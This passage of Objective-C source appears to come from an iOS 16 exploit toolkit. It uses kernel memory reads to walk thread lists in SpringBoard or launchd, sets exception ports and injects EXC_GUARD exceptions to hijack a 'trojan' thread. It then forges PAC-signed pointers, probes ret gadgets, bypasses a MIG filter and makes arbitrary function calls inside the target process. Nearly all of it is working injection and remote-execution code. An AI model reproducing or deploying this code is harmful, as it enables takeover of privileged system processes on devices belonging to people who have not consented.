    uint64_t firstPortAddr = rc_task_get_ipc_port_object(selfTask, firstExceptionPort);
    uint64_t secondPortAddr = rc_task_get_ipc_port_object(selfTask, secondExceptionPort);
    if (!firstPortAddr || !secondPortAddr) {
        mach_port_destruct(mach_task_self_, firstExceptionPort, 0, 0);
        mach_port_destruct(mach_task_self_, secondExceptionPort, 0, 0);
        return -1;
    }

    pthread_t dummyThread = NULL;
    void *dummyFunc = dlsym(RTLD_DEFAULT, "getpid");
    if (!dummyFunc) {
        mach_port_destruct(mach_task_self_, firstExceptionPort, 0, 0);
        mach_port_destruct(mach_task_self_, secondExceptionPort, 0, 0);
        return -1;
    }
    int dummyErr = pthread_create_suspended_np(&dummyThread, NULL, (void *(*)(void *))dummyFunc, NULL);
    if (dummyErr != 0 || !dummyThread) {
        mach_port_destruct(mach_task_self_, firstExceptionPort, 0, 0);
        mach_port_destruct(mach_task_self_, secondExceptionPort, 0, 0);
        return -1;
    }
    mach_port_t dummyThreadMach = pthread_mach_thread_np(dummyThread);
    if (dummyThreadMach == MACH_PORT_NULL) {
        pthread_cancel(dummyThread);
        mach_port_destruct(mach_task_self_, firstExceptionPort, 0, 0);
        mach_port_destruct(mach_task_self_, secondExceptionPort, 0, 0);
        return -1;
    }

    uint64_t dummyThreadAddr = rc_task_get_ipc_port_kobject(selfTask, dummyThreadMach);
    uint64_t dummyThreadTro = ds_kread64(dummyThreadAddr + off_thread_t_tro);
    mach_port_t threadSelf = mach_thread_self();
    uint64_t selfThreadAddr = rc_task_get_ipc_port_kobject(selfTask, threadSelf);
    uint32_t selfThreadCtid = ds_kread32(selfThreadAddr + off_thread_ctid);
    if (!dummyThreadAddr || !dummyThreadTro || !selfThreadAddr) {
        pthread_cancel(dummyThread);
        mach_port_deallocate(mach_task_self_, threadSelf);
        mach_port_destruct(mach_task_self_, firstExceptionPort, 0, 0);
        mach_port_destruct(mach_task_self_, secondExceptionPort, 0, 0);
        return -1;
    }
    mach_port_deallocate(mach_task_self_, threadSelf);

    _creatingExtraThread = false;
    _firstExceptionPort = firstExceptionPort;
    _secondExceptionPort = secondExceptionPort;
    _firstExceptionPortAddr = firstPortAddr;
    _secondExceptionPortAddr = secondPortAddr;
    _dummyThread = dummyThread;
    _dummyThreadMach = dummyThreadMach;
    _dummyThreadAddr = dummyThreadAddr;
    _dummyThreadTro = dummyThreadTro;
    _selfThreadAddr = selfThreadAddr;
    _selfThreadCtid = selfThreadCtid;
    _trojanMemIsStackFallback = false;
    _trojanMemScratchOffset = 0;
    self.threadList = [NSMutableArray new];

    int retryCount = 0;
    int validThreadCount = 0;
    int successThreadCount = 0;
    BOOL useSpringBoardActiveScan = strcmp(process, "SpringBoard") == 0;
    int targetSuccessThreadCount = strcmp(process, "SpringBoard") == 0 ? 1 : (strcmp(process, "launchd") == 0 ? 8 : 1);
    BOOL allowInactiveFallback = strcmp(process, "SpringBoard") == 0 && !useSpringBoardActiveScan;
    uint64_t inactiveFallbackThread = 0;
    uint64_t inactiveFallbackKstack = 0;
    uint32_t taskThreadsHeadOffset = rc_ios16_task_threads_head_offset();
    uint64_t firstEntry = ds_kread64(_taskAddr + taskThreadsHeadOffset);
    uint64_t firstThread = rc_resolve_task_thread_entry(firstEntry, _taskAddr);
    uint64_t currThread = firstThread;
    RC_IOS16_DEBUG_LOG("(rc.iOS16) %s task_threads.next=0x%llx thread_ro=0x%llx proc=0x%llx task=0x%llx expected_task=0x%llx head_off=0x%x runtime_head_off=0x%x\n",
           process, firstEntry, firstThread ? thread_get_t_tro(firstThread) : 0, procAddr, _taskAddr, _taskAddr,
           taskThreadsHeadOffset, off_task_threads_next);
    RC_IOS16_DEBUG_LOG("(rc.iOS16) %s target success threads=%d\n", process, targetSuccessThreadCount);
    fflush(stdout);
    if (!firstThread) {
        [self destroyRemoteCall];
        return -1;
    }

    _trojanThreadAddr = 0;
    if (useMigFilterBypass) {
        mig_bypass_resume();
    }

    if (useSpringBoardActiveScan) {
        int maxRounds = (RC_IOS16_ACTIVE_SCAN_SECONDS * 1000000) / RC_IOS16_ACTIVE_SCAN_INTERVAL_US;
        uint64_t activeThread = 0;
        BOOL activeThreadInjected = NO;

        RC_IOS16_DEBUG_LOG("(rc.iOS16) SpringBoard active-scan begin seconds=%d interval_us=%d rounds=%d\n",
               RC_IOS16_ACTIVE_SCAN_SECONDS, RC_IOS16_ACTIVE_SCAN_INTERVAL_US, maxRounds);
        fflush(stdout);

        for (int round = 0; round < maxRounds && !activeThread; round++) {
            rc_ios16_poke_first_exception_target(process, round);
            uint64_t scanEntry = ds_kread64(_taskAddr + taskThreadsHeadOffset);
            uint64_t scanThread = rc_resolve_task_thread_entry(scanEntry, _taskAddr);
            int scanned = 0;

            while (scanThread && scanned < RC_IOS16_MAX_THREAD_CANDIDATES) {
                uint64_t scanTask = thread_get_task(scanThread);
                if (!rc_same_ptr(scanTask, _taskAddr)) {
                    break;
                }

                uint64_t scanCpuData = rc_ios16_thread_cpu_datap(scanThread);
                uint64_t scanActive = scanCpuData ? ds_kread64(scanCpuData + RC_IOS16_OFF_CPU_ACTIVE_THREAD) : 0;
                if (scanCpuData && rc_kernel_ptr_matches(scanActive, scanThread)) {
                    uint64_t scanKstack = thread_get_kstackptr(scanThread);
                    if (!scanKstack) {
                        RC_IOS16_DEBUG_LOG("(rc.iOS16) SpringBoard active-scan skip active thread with zero kstack round=%d scanned=%d thread=0x%llx cpuData=0x%llx active=0x%llx\n",
                               round, scanned, scanThread, scanCpuData, scanActive);
                        fflush(stdout);
                        uint64_t next = ds_kread64(scanThread + rc_thread_task_threads_offset());
                        if (rc_ios16_is_task_thread_head(next, _taskAddr)) {
                            break;
                        }
                        scanThread = rc_resolve_task_thread_entry(next, _taskAddr);
                        scanned++;
                        continue;
                    }
                    activeThread = scanThread;
                    if ([_threadList containsObject:@(activeThread)]) {
                        uint64_t next = ds_kread64(scanThread + rc_thread_task_threads_offset());
                        if (rc_ios16_is_task_thread_head(next, _taskAddr)) {
                            break;
                        }
                        scanThread = rc_resolve_task_thread_entry(next, _taskAddr);
                        activeThread = 0;
                        scanned++;
                        continue;
                    }
                    RC_IOS16_DEBUG_LOG("(rc.iOS16) SpringBoard active-scan HIT round=%d scanned=%d thread=0x%llx cpuData=0x%llx active=0x%llx\n",
                           round, scanned, activeThread, scanCpuData, scanActive);
                    rc_ios16_log_thread_machine_probe(activeThread, "active-scan-hit");
                    fflush(stdout);
                    uint64_t recheckCpuData = rc_ios16_thread_cpu_datap(activeThread);
                    uint64_t recheckActive = recheckCpuData ? ds_kread64(recheckCpuData + RC_IOS16_OFF_CPU_ACTIVE_THREAD) : 0;
                    uint64_t recheckKstack = thread_get_kstackptr(activeThread);
                    if (!recheckCpuData || !rc_kernel_ptr_matches(recheckActive, activeThread) || !recheckKstack) {
                        RC_IOS16_DEBUG_LOG("(rc.iOS16) SpringBoard active-scan stale HIT before setExceptionPort round=%d scanned=%d thread=0x%llx cpuData=0x%llx active=0x%llx kstack=0x%llx; keep scanning\n",
                               round, scanned, activeThread, recheckCpuData, recheckActive, recheckKstack);
                        fflush(stdout);
                        activeThread = 0;
                        uint64_t next = ds_kread64(scanThread + rc_thread_task_threads_offset());
                        if (rc_ios16_is_task_thread_head(next, _taskAddr)) {
                            break;
                        }
                        scanThread = rc_resolve_task_thread_entry(next, _taskAddr);
                        scanned++;
                        continue;
                    }
                    RC_IOS16_DEBUG_LOG("(rc.iOS16) SpringBoard active-scan setExceptionPort begin thread=0x%llx port=0x%x\n",
                           activeThread, firstExceptionPort);
                    fflush(stdout);
                    BOOL activeSetPortOK = [self setExceptionPortOnThread:firstExceptionPort forThread:activeThread useMigFilterBypass:useMigFilterBypass];
                    RC_IOS16_DEBUG_LOG("(rc.iOS16) SpringBoard active-scan setExceptionPort result=%d thread=0x%llx\n",
                           activeSetPortOK, activeThread);
                    fflush(stdout);
                    if (!activeSetPortOK) {
                        RC_IOS16_DEBUG_LOG("(rc.iOS16) SpringBoard active-scan setExceptionPort failed thread=0x%llx; keep scanning\n",
                               activeThread);
                        fflush(stdout);
                        self.lastError = [NSString stringWithFormat:@"iOS16 SpringBoard active-scan setExceptionPort failed thread=0x%llx", activeThread];
                        activeThread = 0;
                    } else {
                        RC_IOS16_DEBUG_LOG("(rc.iOS16) SpringBoard active-scan immediate inject after setExceptionPort thread=0x%llx\n",
                               activeThread);
                        fflush(stdout);
                        rc_ios16_log_guard_target("before-active-scan-inject", activeThread, firstPortAddr);
                        RC_IOS16_DEBUG_LOG("(rc.iOS16) SpringBoard active-scan injectguardexc begin thread=0x%llx guard=0x%llx\n",
                               activeThread, guardCode);
                        fflush(stdout);
                        BOOL activeInjectOK = injectguardexc(activeThread, guardCode);
                        RC_IOS16_DEBUG_LOG("(rc.iOS16) SpringBoard active-scan injectguardexc result=%d thread=0x%llx\n",
                               activeInjectOK, activeThread);
                        fflush(stdout);
                        if (!activeInjectOK) {
                            RC_IOS16_DEBUG_LOG("(rc.iOS16) SpringBoard active-scan Inject EXC_GUARD failed thread=0x%llx; keep scanning\n",
                                   activeThread);
                            fflush(stdout);
                            activeThread = 0;
                        } else {
                            _trojanThreadAddr = activeThread;
                            g_rc_ios16_last_active_injected_thread = activeThread;
                            successThreadCount++;
                            [_threadList addObject:@(activeThread)];
                            activeThreadInjected = YES;
                            RC_IOS16_DEBUG_LOG("(rc.iOS16) SpringBoard active-scan Inject EXC_GUARD on thread:0x%llx OK\n",
                                   activeThread);
                            rc_ios16_log_guard_target("after-active-scan-inject", activeThread, firstPortAddr);
                            rc_ios16_propagate_guard_ast_to_cpu(activeThread, "active-scan");
                            rc_ios16_wait_guard_ast_changed(activeThread);
                            rc_ios16_log_guard_target("after-active-scan-500ms", activeThread, firstPortAddr);
                        }
                    }
                    break;
                }

                uint64_t next = ds_kread64(scanThread + rc_thread_task_threads_offset());
                if (rc_ios16_is_task_thread_head(next, _taskAddr)) {
                    break;
                }
                scanThread = rc_resolve_task_thread_entry(next, _taskAddr);
                scanned++;
            }

            if (!activeThread) {
                if ((round % 20) == 0) {
                    RC_IOS16_DEBUG_LOG("(rc.iOS16) SpringBoard active-scan round=%d/%d no-active scanned=%d\n",
                           round + 1, maxRounds, scanned);
                    fflush(stdout);
                }
                usleep(RC_IOS16_ACTIVE_SCAN_INTERVAL_US);
            }
        }

        if (!activeThreadInjected) {
            RC_IOS16_DEBUG_LOG("(rc.iOS16) SpringBoard active-scan no injectable active thread after %d seconds; activeThread=0x%llx threadList=%lu success=%d; aborting before inactive fallback\n",
                   RC_IOS16_ACTIVE_SCAN_SECONDS,
                   activeThread,
                   (unsigned long)_threadList.count,
                   successThreadCount);
            fflush(stdout);
            self.lastError = [NSString stringWithFormat:@"iOS16 SpringBoard active-scan found no injectable active thread after %d seconds", RC_IOS16_ACTIVE_SCAN_SECONDS];
            if (useMigFilterBypass) {
                mig_bypass_pause();
            }
            [self destroyRemoteCall];
            return -1;
        }

        currThread = activeThread;
        firstThread = activeThread;
        validThreadCount = 0;
        retryCount = 0;
        RC_IOS16_DEBUG_LOG("(rc.iOS16) SpringBoard active-scan selected injected thread=0x%llx\n",
               activeThread);
        fflush(stdout);
    }

    while (currThread && successThreadCount < targetSuccessThreadCount && validThreadCount < RC_IOS16_MAX_THREAD_CANDIDATES && retryCount < 3) {
        uint64_t task = thread_get_task(currThread);
        if (!task) {
            if (!validThreadCount) {
                printf("(rc) failed on getting first thread at all, resetting\n");
                firstEntry = ds_kread64(_taskAddr + taskThreadsHeadOffset);
                firstThread = rc_resolve_task_thread_entry(firstEntry, _taskAddr);
                currThread = firstThread;
                retryCount++;
                continue;
            }
            break;
        }

        if (rc_same_ptr(task, _taskAddr)) {
            rc_ios16_log_thread_machine_probe(currThread, "candidate");
            uint64_t candidateKstack = thread_get_kstackptr(currThread);
            uint64_t candidateCpuData = rc_ios16_thread_cpu_datap(currThread);
            uint64_t candidateActive = candidateCpuData ? ds_kread64(candidateCpuData + RC_IOS16_OFF_CPU_ACTIVE_THREAD) : 0;
            RC_IOS16_DEBUG_LOG("(rc.iOS16) candidate thread=0x%llx kstack=0x%llx cpuData=0x%llx active=0x%llx\n",
                   currThread, candidateKstack, candidateCpuData, candidateActive);
            fflush(stdout);
            if (!candidateCpuData || !rc_kernel_ptr_matches(candidateActive, currThread)) {
                if (allowInactiveFallback && (!inactiveFallbackThread || (!inactiveFallbackKstack && candidateKstack))) {
                    inactiveFallbackThread = currThread;
                    inactiveFallbackKstack = candidateKstack;
                    RC_IOS16_DEBUG_LOG("(rc.iOS16) remember inactive fallback thread=0x%llx kstack=0x%llx cpuData=0x%llx active=0x%llx\n",
                           inactiveFallbackThread, inactiveFallbackKstack, candidateCpuData, candidateActive);
                    fflush(stdout);
                }
                RC_IOS16_DEBUG_LOG("(rc.iOS16) accept inactive candidate lara-style: current=0x%llx kstack=0x%llx cpuData=0x%llx active=0x%llx\n",
                       currThread, candidateKstack, candidateCpuData, candidateActive);
                fflush(stdout);
            }

            if (![self setExceptionPortOnThread:firstExceptionPort forThread:currThread useMigFilterBypass:useMigFilterBypass]) {
                printf("(rc) Set exception port on thread:0x%llx failed\n", (unsigned long long)currThread);
                if (successThreadCount > 0) {
                    RC_IOS16_DEBUG_LOG("(rc.iOS16) set_exception failed after injected threads=%d; stop scanning and wait for first exception\n",
                           successThreadCount);
                    fflush(stdout);
                    break;
                }
                uint64_t next = ds_kread64(currThread + rc_thread_task_threads_offset());
                RC_IOS16_DEBUG_LOG("(rc.iOS16) advancing to next thread entry after set_exception failure: current=0x%llx next=0x%llx\n", currThread, next);
                if (rc_ios16_is_task_thread_head(next, _taskAddr)) {
                    RC_IOS16_DEBUG_LOG("(rc.iOS16) stop scanning after set_exception failure at task thread queue head\n");
                    fflush(stdout);
                    break;
                }
                currThread = rc_resolve_task_thread_entry(next, _taskAddr);
                if (!currThread) {
                    break;
                }
                retryCount++;
                continue;
            }

            rc_ios16_log_guard_target("before-inject", currThread, firstPortAddr);
            if (!injectguardexc(currThread, guardCode)) {
                printf("(rc) Inject EXC_GUARD on thread:0x%llx failed, not injecting\n", (unsigned long long)currThread);
                if (successThreadCount > 0) {
                    RC_IOS16_DEBUG_LOG("(rc.iOS16) guard injection failed after injected threads=%d; stop scanning and wait for first exception\n",
                           successThreadCount);
                    fflush(stdout);
                    break;
                }
                uint64_t next = ds_kread64(currThread + rc_thread_task_threads_offset());
                RC_IOS16_DEBUG_LOG("(rc.iOS16) advancing to next thread entry after guard injection failure: current=0x%llx next=0x%llx\n", currThread, next);
                if (rc_ios16_is_task_thread_head(next, _taskAddr)) {
                    RC_IOS16_DEBUG_LOG("(rc.iOS16) stop scanning after guard injection failure at task thread queue head\n");
                    fflush(stdout);
                    break;
                }
                currThread = rc_resolve_task_thread_entry(next, _taskAddr);
                if (!currThread) {
                    break;
                }
                retryCount++;
                continue;
            }

            _trojanThreadAddr = currThread;
            successThreadCount++;
            [_threadList addObject:@(currThread)];
            printf("(rc) Inject EXC_GUARD on thread:0x%llx OK\n", (unsigned long long)currThread);
            rc_ios16_log_guard_target("after-inject", currThread, firstPortAddr);
            rc_ios16_propagate_guard_ast_to_cpu(currThread, "after-inject");
            rc_ios16_wait_guard_ast_changed(currThread);
            rc_ios16_log_guard_target("after-500ms", currThread, firstPortAddr);
            validThreadCount++;
        } else if (task && !validThreadCount) {
            printf("(rc) Got weird tro on first thread, resetting\n");
            firstEntry = ds_kread64(_taskAddr + taskThreadsHeadOffset);
            currThread = rc_resolve_task_thread_entry(firstEntry, _taskAddr);
            retryCount++;
            continue;
        }

        uint64_t nextEntry = ds_kread64(currThread + rc_thread_task_threads_offset());
        if (!nextEntry) {
            if (!validThreadCount) {
                printf("(rc) Got empty next thread. Retry\n");
                firstEntry = ds_kread64(_taskAddr + taskThreadsHeadOffset);
                currThread = rc_resolve_task_thread_entry(firstEntry, _taskAddr);
                retryCount++;
                continue;
            }
            printf("(rc) Break because of empty next thread\n");
            break;
        }
        if (rc_ios16_is_task_thread_head(nextEntry, _taskAddr)) {
            RC_IOS16_DEBUG_LOG("(rc.iOS16) reached task thread queue head after current=0x%llx; stop scanning\n", currThread);
            fflush(stdout);
            break;
        }
        currThread = rc_resolve_task_thread_entry(nextEntry, _taskAddr);
        if (!currThread) {
            break;
        }
    }

    if (successThreadCount == 0 && inactiveFallbackThread) {
        RC_IOS16_DEBUG_LOG("(rc.iOS16) trying inactive fallback thread=0x%llx kstack=0x%llx\n",
               inactiveFallbackThread, inactiveFallbackKstack);
        fflush(stdout);

        if ([self setExceptionPortOnThread:firstExceptionPort forThread:inactiveFallbackThread useMigFilterBypass:useMigFilterBypass]) {
            rc_ios16_log_guard_target("before-inactive-fallback-inject", inactiveFallbackThread, firstPortAddr);
            if (injectguardexc(inactiveFallbackThread, guardCode)) {
                _trojanThreadAddr = inactiveFallbackThread;
                successThreadCount++;
                [_threadList addObject:@(inactiveFallbackThread)];
                RC_IOS16_DEBUG_LOG("(rc.iOS16) inactive fallback Inject EXC_GUARD on thread:0x%llx OK\n",
                       inactiveFallbackThread);
                rc_ios16_log_guard_target("after-inactive-fallback-inject", inactiveFallbackThread, firstPortAddr);
                rc_ios16_propagate_guard_ast_to_cpu(inactiveFallbackThread, "inactive-fallback");
                rc_ios16_wait_guard_ast_changed(inactiveFallbackThread);
                rc_ios16_log_guard_target("after-inactive-fallback-500ms", inactiveFallbackThread, firstPortAddr);
            } else {
                RC_IOS16_DEBUG_LOG("(rc.iOS16) inactive fallback Inject EXC_GUARD on thread:0x%llx failed\n",
                       inactiveFallbackThread);
            }
        } else {
            RC_IOS16_DEBUG_LOG("(rc.iOS16) inactive fallback setExceptionPort failed thread=0x%llx\n",
                   inactiveFallbackThread);
        }
        fflush(stdout);
    }

    if (useMigFilterBypass) {
        mig_bypass_pause();
    }

    RC_IOS16_DEBUG_LOG("(rc.iOS16) %s first-exception target threads=%d max_valid=%d\n", process, successThreadCount, RC_IOS16_MAX_THREAD_CANDIDATES);
    printf("(rc) Valid threads: %d\n", validThreadCount);
    printf("(rc) Injected threads: %d\n", successThreadCount);
    fflush(stdout);

    if (_threadList.count == 0) {
        printf("(rc) Exception injection failed. Aborting.\n");
        [self destroyRemoteCall];
        return -1;
    }

    excmsg exc;
    g_rc_ios16_last_active_injected_thread = 0;
    if (!rc_ios16_wait_first_exception(firstExceptionPort, &exc, process, _threadList)) {
        printf("(rc) Failed to receive first exception\n");
        for (NSNumber *thread in _threadList) {
            rc_ios16_log_guard_target("before-timeout-clear", thread.unsignedLongLongValue, firstPortAddr);
            printf("(rc) Clearing pending EXC_GUARD after first-exception timeout: 0x%llx\n", thread.unsignedLongLongValue);
            rc_ios16_clear_guard_ast_from_cpu(thread.unsignedLongLongValue, "timeout");
            clearguardexc(thread.unsignedLongLongValue);
        }
        [self destroyRemoteCall];
        return -1;
    }

    if (g_rc_ios16_last_active_injected_thread) {
        BOOL observedThreadWasInjected = NO;
        for (NSNumber *threadValue in _threadList) {
            if (rc_kernel_ptr_matches(threadValue.unsignedLongLongValue, g_rc_ios16_last_active_injected_thread)) {
                observedThreadWasInjected = YES;
                break;
            }
        }
        if (observedThreadWasInjected && !rc_kernel_ptr_matches(_trojanThreadAddr, g_rc_ios16_last_active_injected_thread)) {
            RC_IOS16_DEBUG_LOG("(rc.iOS16) first exception attributed to active thread: old_trojan=0x%llx active=0x%llx\n",
                   _trojanThreadAddr, g_rc_ios16_last_active_injected_thread);
            fflush(stdout);
            _trojanThreadAddr = g_rc_ios16_last_active_injected_thread;
        }
    }

    memcpy(&_originalState, &exc.threadState, sizeof(arm_thread_state64_internal));
    if (g_rc_ios16_first_landing_pacia_enabled) {
        NSMutableString *paciaResult = g_rc_ios16_first_landing_pacia_result;
        if (paciaResult) {
            [paciaResult appendFormat:@"process=%s task=0x%llx first_port=0x%x first_port_obj=0x%llx trojan_thread=0x%llx thread_count=%lu\n",
             process,
             _taskAddr,
             firstExceptionPort,
             firstPortAddr,
             _trojanThreadAddr,
            (unsigned long)_threadList.count];
            rc_append_exception_state_inventory(paciaResult, "first-exception", &exc, _trojanThreadAddr, firstPortAddr);
            BOOL ok = [self runFirstLandingPaciaProbeWithResult:paciaResult exceptionPort:firstExceptionPort exception:&exc thread:_trojanThreadAddr firstPortAddr:firstPortAddr];
            [paciaResult appendFormat:@"probe_result=%d\n", ok];
        } else {
            statereply(&exc, &exc.threadState);
        }
        [self destroyRemoteCall];
        return 0;
    }
    if (g_rc_ios16_first_landing_inventory_enabled) {
        NSMutableString *inventory = g_rc_ios16_first_landing_inventory_result;
        if (inventory) {
            [inventory appendFormat:@"process=%s task=0x%llx first_port=0x%x first_port_obj=0x%llx trojan_thread=0x%llx thread_count=%lu\n",
             process,
             _taskAddr,
             firstExceptionPort,
             firstPortAddr,
             _trojanThreadAddr,
             (unsigned long)_threadList.count];
            rc_append_exception_state_inventory(inventory, "first-exception", &exc, _trojanThreadAddr, firstPortAddr);
        }
        for (NSNumber *thread in _threadList) {
            rc_ios16_clear_guard_ast_from_cpu(thread.unsignedLongLongValue, "first-landing-inventory");
            clearguardexc(thread.unsignedLongLongValue);
        }
        BOOL replied = statereply(&exc, &exc.threadState);
        if (inventory) {
            [inventory appendFormat:@"reply_original_state=%d\n", replied];
        }
        [self destroyRemoteCall];
        return replied ? 0 : -1;
    }
    for (NSNumber *thread in _threadList) {
        rc_ios16_clear_guard_ast_from_cpu(thread.unsignedLongLongValue, "success");
        clearguardexc(thread.unsignedLongLongValue);
    }
    printf("(rc) Finish clearing EXC_GUARD from all other threads...\n");

    excmsg exc2;
    int desiredTimeout = 1500;
    while (waitexc(firstExceptionPort, &exc2, desiredTimeout, false)) {
        statereply(&exc2, &exc2.threadState);
    }

    uint64_t trojanMemTemp = nativestrip((uint64_t)exc.threadState.__sp) - 0x4000ULL;
    printf("(rc) trojanMemTemp: 0x%llx\n", trojanMemTemp);
    fflush(stdout);

    _vmMap = task_get_vm_map(_taskAddr);
    printf("(rc) vmMap: 0x%llx\n", _vmMap);
    fflush(stdout);

    uint64_t firstThreadParkTrap = FAKE_PC_TROJAN_CREATOR;
    _firstThreadReturnTrap = FAKE_LR_TROJAN_CREATOR;
    _secondThreadReturnTrap = FAKE_LR_TROJAN;
    _originalThreadNeedsRestore = true;

    arm_thread_state64_internal parkState = exc.threadState;
    [self signState:_trojanThreadAddr withState:&parkState pc:firstThreadParkTrap lr:_firstThreadReturnTrap];
    if (!statereply(&exc, &parkState)) {
        [self destroyRemoteCall];
        return -1;
    }

    rc_ios16_log_local_symbol_probe("getpid", (void *)getpid);
    rc_ios16_log_local_symbol_probe("pthread_create_suspended_np", (void *)pthread_create_suspended_np);
    rc_ios16_log_local_symbol_probe("pthread_create", (void *)pthread_create);
    rc_ios16_log_local_symbol_probe("pthread_mach_thread_np", (void *)pthread_mach_thread_np);

    uint64_t retGadget = rc_ios16_find_ret_gadget_near((void *)getpid);
    rc_ios16_log_local_symbol_probe("ret_gadget_near_getpid", (void *)(uintptr_t)retGadget);
    uint64_t retProbeArg = 0x123456789abcdef0ULL;
    uint64_t retProbeArgs[] = { retProbeArg };
    uint64_t retProbe = retGadget ? [self doRemoteCallTempWithTimeout:100
                                                          functionName:(char *)"ret_gadget"
                                                       functionPointer:(void *)retGadget
                                                                  args:retProbeArgs
                                                              argCount:1] : 0;
    RC_IOS16_DEBUG_LOG("(rc.iOS16) ret gadget probe addr=0x%llx arg=0x%llx ret=0x%llx\n",
           retGadget,
           retProbeArg,
           retProbe);
    fflush(stdout);
    if (retProbe != retProbeArg) {
        [self destroyRemoteCall];
        return -1;
    }

    uint64_t threadStartTrap = FAKE_PC_TROJAN;
    uint64_t remoteCrashSigned = remotepac(_trojanThreadAddr, threadStartTrap, 0);
    printf("(rc) remoteCrashSigned: 0x%llx\n", remoteCrashSigned);
    fflush(stdout);
    if (!remoteCrashSigned) {
        [self destroyRemoteCall];
        return -1;
    }

    uint64_t pthreadCreateCommon = rc_ios16_resolve_second_unconditional_branch_target("pthread_create_suspended_np", (void *)pthread_create_suspended_np);
    rc_ios16_log_local_symbol_probe("pthread_create_common_ios16", (void *)(uintptr_t)pthreadCreateCommon);
    if (!pthreadCreateCommon) {
        [self destroyRemoteCall];
        return -1;
    }

    uint64_t createThreadArgs[] = {
        trojanMemTemp,
        0,
        remoteCrashSigned,
        0,
        2,
    };
    RC_IOS16_DEBUG_LOG("(rc.iOS16) pthread_create_common temp-call begin func=0x%llx slot=0x%llx attr=0x0 start=0x%llx arg=0x0 flags=0x2 remoteCrashSigned=0x%llx\n",
           pthreadCreateCommon,
           trojanMemTemp,
           threadStartTrap,
           remoteCrashSigned);
    fflush(stdout);
    uint64_t createThreadRet = [self doRemoteCallTempWithTimeout:100
                                                    functionName:(char *)"pthread_create_common_ios16"
                                                 functionPointer:(void *)(uintptr_t)pthreadCreateCommon
                                                            args:createThreadArgs
                                                        argCount:5];
    RC_IOS16_DEBUG_LOG("(rc.iOS16) pthread_create_common temp-call end ret=0x%llx\n", createThreadRet);
    fflush(stdout);
    printf("(rc) trojanMemTemp: 0x%llx\n", trojanMemTemp);
    uint64_t pthreadAddr = self[trojanMemTemp].value64;
    printf("(rc) pthreadAddr: 0x%llx\n", pthreadAddr);
    if (createThreadRet != 0 || !pthreadAddr) {
        if (strcmp(process, "SpringBoard") == 0) {
            RC_IOS16_DEBUG_LOG("(rc.iOS16) pthread_create_suspended_np did not produce a pthread for SpringBoard; treating init as failed to avoid fake success\n");
            fflush(stdout);
            self.lastError = @"iOS16 SpringBoard RemoteCall needs a working extra thread; pthread_create_suspended_np returned no pthread";
            [self destroyRemoteCall];
            return -1;
        }
        RC_IOS16_DEBUG_LOG("(rc.iOS16) pthread_create_suspended_np unavailable through temp RC; falling back to original thread only\n");
        fflush(stdout);
        _creatingExtraThread = false;
        goto ios16_no_extra_thread;
    }

    uint64_t callThreadPort = RemoteArbCallTempWithTimeout(100, self, pthread_mach_thread_np, pthreadAddr);
    printf("(rc) callThreadPort: 0x%llx\n", callThreadPort);
    if (!callThreadPort) {
        [self destroyRemoteCall];
        return -1;
    }
    _callThreadAddr = rc_task_get_ipc_port_kobject(_taskAddr, (mach_port_t)callThreadPort);
    if (!_callThreadAddr) {
        [self destroyRemoteCall];
        return -1;
    }

    if (useMigFilterBypass) {
        mig_bypass_resume();
    }
    if (![self setExceptionPortOnThread:secondExceptionPort forThread:_callThreadAddr useMigFilterBypass:useMigFilterBypass]) {
        if (useMigFilterBypass) {
            mig_bypass_pause();
        }
        [self destroyRemoteCall];
        return -1;
    }
    if (useMigFilterBypass) {
        mig_bypass_pause();
    }

    printf("(rc) All good! Resuming trojan thread...\n");
    RemoteArbCallTempWithTimeout(100, self, thread_resume, callThreadPort);
    RC_IOS16_DEBUG_LOG("(rc.iOS16) thread_resume returned to trap; treating new thread as resumed\n");
    _creatingExtraThread = true;

    if (_creatingExtraThread) {
        printf("(rc) New thread created, resuming original\n");
        [self restoreTrojanThreadWithState:&_originalState];
        _trojanThreadAddr = _callThreadAddr;
    }

ios16_no_extra_thread:
    RC_IOS16_DEBUG_LOG("(rc.iOS16) Continuing with original thread as temp caller\n");

    _pid = (int)ds_kread32(procAddr + off_proc_p_pid);
    printf("(rc) Task pid: %d\n", _pid);
    if (_pid <= 0) {
        [self destroyRemoteCall];
        return -1;
    }

    if (!_creatingExtraThread) {
        _trojanMem = trojanMemTemp;
        _trojanMemIsStackFallback = true;
        _trojanMemScratchOffset = 0;
        uint8_t *zeroPage = calloc(1, PAGE_SIZE);
        BOOL clearedStackScratch = zeroPage && [self remote_write:_trojanMem from:zeroPage size:PAGE_SIZE];
        free(zeroPage);
        RC_IOS16_DEBUG_LOG("(rc.iOS16) using stack fallback trojanMem=0x%llx clear=%d\n",
               _trojanMem,
               clearedStackScratch);
        fflush(stdout);
        if (!clearedStackScratch) {
            _trojanMem = 0;
            _trojanMemIsStackFallback = false;
            _trojanMemScratchOffset = 0;
            [self destroyRemoteCall];
            return -1;
        }
    } else {
        _trojanMem = RemoteArbCallWithTimeout(100, self, mmap, 0, PAGE_SIZE, VM_PROT_READ | VM_PROT_WRITE, MAP_PRIVATE | MAP_ANON, (uint64_t)-1, 0);
        _trojanMemIsStackFallback = false;
        _trojanMemScratchOffset = 0;
    }
    if (!_trojanMem || _trojanMem == UINT64_MAX) {
        _trojanMem = 0;
        _trojanMemIsStackFallback = false;
        _trojanMemScratchOffset = 0;
        [self destroyRemoteCall];
        return -1;
    }

    if (!_trojanMemIsStackFallback) {
        RemoteArbCallWithTimeout(100, self, memset, _trojanMem, 0, PAGE_SIZE);
    }
    _success = true;
    printf("(rc) Finished successfully\n");
    return 0;
}

@end
